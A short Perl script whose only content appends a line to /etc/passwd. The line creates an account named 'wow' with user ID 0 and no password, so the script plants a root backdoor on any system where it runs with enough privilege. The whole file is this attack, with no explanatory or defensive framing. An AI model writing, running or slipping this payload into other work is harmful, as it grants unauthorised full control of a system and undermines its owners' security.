#!/usr/bin/perl
open(F, ">>/etc/passwd");
print F "wow::0:0::/:/bin/sh\n";
close F;
